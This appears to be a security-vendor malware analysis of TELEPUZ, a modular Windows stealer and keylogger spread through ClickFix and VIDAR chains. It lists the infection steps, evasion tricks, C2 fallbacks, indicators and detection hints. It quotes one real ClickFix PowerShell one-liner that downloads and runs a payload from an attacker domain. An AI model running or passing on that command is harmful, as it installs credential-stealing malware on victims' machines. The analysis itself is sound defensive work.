# Source: TELEPUZ: a modular MaaS malware spreading via CLICKFIX-VIDAR chains

**URL:** https://www.elastic.co/security-labs/telepuz-maas-malware-clickfix  
**Date:** 16 July 2026  
**Author:** Cyril François (Elastic Security Labs)  
**TLP:** CLEAR (assumed)  
**Malware:** TELEPUZ (modular MaaS), delivered via CLICKFIX + VIDAR Go variant  
**Status:** Active development / possible new MaaS since late April 2026

## Summary

TELEPUZ is a lightweight, modular, full-featured Windows malware written in C, actively developed and spreading via ClickFix → VIDAR chains. It uses WebSockets for C2, supports multiple modules (stealer, keylogger, webinject, Chrome cookie extractor), indirect syscalls, string encryption (custom RC4), import hashing, garbage instructions, anti-VM/anti-sandbox, and multi-source C2 fallback (Telegram, Steam, DNS, Polygon blockchain). Observed since late April 2026 with daily builds appearing on VirusTotal.

## Infection Chain

1. ClickFix social engineering: user is prompted to paste/execute a PowerShell one-liner.
2. PowerShell downloads and executes VIDAR Go variant (hash 580b441e2961739fd26e54e0a0ea08351cb10a51839519fc722cfa39ecd0c954) from memshowblob[.]forum.
3. VIDAR downloads TELEPUZ stager (install.exe / ~13-15 KB PE, hash 03fa348b70819296c958c842e7646b3b7efe5fa217ed5098143003c47995a746) and main DLL (telepuz.dll) from hurgadatour[.]shop.
4. Stager installs DLL to configured folder and executes via rundll32 with chosen export.
5. Main payload (reference hash 58aec6e3835aaf20f7b4a7e308b36a19e7454673a6f71783871e9bcf6cae8eed) re-executes under rundll32/svchost, installs persistence as service “CipherAllocator”, performs anti-VM checks, elevates, and starts WebSocket C2 loop.

Example ClickFix command:
```
C:\WINDOWS\system32\WindowsPowerShell\v1.0\PowerShell.exe -NoP -w h -ep bypass -c "$h='memsho'+'wblob[.]forum';$n='f322a5fa.exe';$u='https://'+$h+'/api/index.php?a=grab';$f=$env:TEMP+'\'+$n;[Net.WebClient]::new().('Down'+'loadFile')($u,$f);ri($f+':Zone.Identifier')-EA 0;& $f"
```

## Key Technical Behaviors

- **Obfuscation**: Garbage instructions, import hashing (custom algorithm starting 0x97C2CA4B), custom RC4 string encryption (constants vary per sample), indirect syscalls (fresh ntdll map + trampolines patched into random system DLL).
- **Anti-analysis**: Hardware checks (<2 CPU, <2 GB RAM, low disk), LCID blacklist for CIS countries, username/computer-name blacklists (sandbox, malware, cuckoo, etc.), display-device hypervisor checks.
- **Persistence**: Service “CipherAllocator” (also PilotmasterMast keys); install paths under %ProgramData% (XeroxPrint, Jundrax, QualcommRF) or %AppData% fallbacks; mutex cfgmgr_mtx (also bginfod_mtx, wfj64_mtx).
- **C2**: WebSocket to /cdn/health?sid=<session_id> (JSON protocol); optional TLS via SChannel. 36 hashed commands (beacon, download/run modules, inject, elevate, keylog, steal, screenshot, etc.).
- **Modules** (downloaded from C2): KeyLogger, Stealer, WebInjector (CDP/WebDriver BiDi, form field swapping for banking), ChromeElevator/cookie extractor.
- **Fallback C2 resolution**: Telegram (t.me/chanadarkpart, XOR “Goodman”), Steam profile, DNS (codebasecode.com), Polygon smart contract (AES-256-CBC key provided).

## Selected IOCs

**Hashes (SHA-256):**
- 580b441e2961739fd26e54e0a0ea08351cb10a51839519fc722cfa39ecd0c954 (VIDAR)
- 03fa348b70819296c958c842e7646b3b7efe5fa217ed5098143003c47995a746 (stager)
- 58aec6e3835aaf20f7b4a7e308b36a19e7454673a6f71783871e9bcf6cae8eed (TELEPUZ main)
- bf3b4e645a3c0c23f87c55971069014f7424ad14497371ee7567eff68ffaf343
- ff791fe1532a2dc3b3c188a71bfd0177f973ef228e4d1dda1db6d3c4b0d62b3e
- a955d7e2819d5fa8b5f879cb970e1a1a91327098a7383f2a03a5e1e7e19435e3 (keylogger)
- 9733a3f6409de81271f21993c7f8b9865ac9f5c68c3d4336e91afe6b312477eb (stealer)
- 444f1c0c82b3f6cc31d685bac68b20edbde5722ce219af9cceab0c2a6537efc1 (webinjector)

**Domains (partial high-signal):**
- memshowblob[.]forum
- hurgadatour[.]shop
- cal.snehamumbai[.]org
- cal.joycedoula[.]com[.]br
- codebasecode[.]com
- chubrik[.]sbs, betalegenda[.]cfd, mavpaprokla[.]lat, comicstar[.]lat, bigblower[.]click, momasites[.]lol / .com, hardenedom[.]shop (and variants), netblokirovka[.]asia (and variants), kidsko[.]shop, mazaporka[.]shop, krabsburger[.]xyz, zewaplus[.]club

**Other:**
- Mutex: cfgmgr_mtx, bginfod_mtx, wfj64_mtx
- Service: CipherAllocator
- IPs: 172.67.215.214, 172.67.165.144
- Fallback sources: t.me/chanadarkpart, steamcommunity.com/profiles/76561199705801219, Polygon contract 0xf55Bea1FdCf1c3ABb39ab92567C09aC1BFf6753E

## Detection Notes from Source

- Hunt for ClickFix PowerShell patterns downloading from memshowblob.forum or similar.
- Monitor rundll32 loading unusual DLLs from %ProgramData% or %AppData% paths that look like printer/driver names.
- WebSocket connections to /cdn/health?sid= patterns.
- Service creation for CipherAllocator / PilotmasterMast.
- Presence of the listed module hashes or mutexes.
- Elastic provides IDA script for string decryption and covers the family in their product.
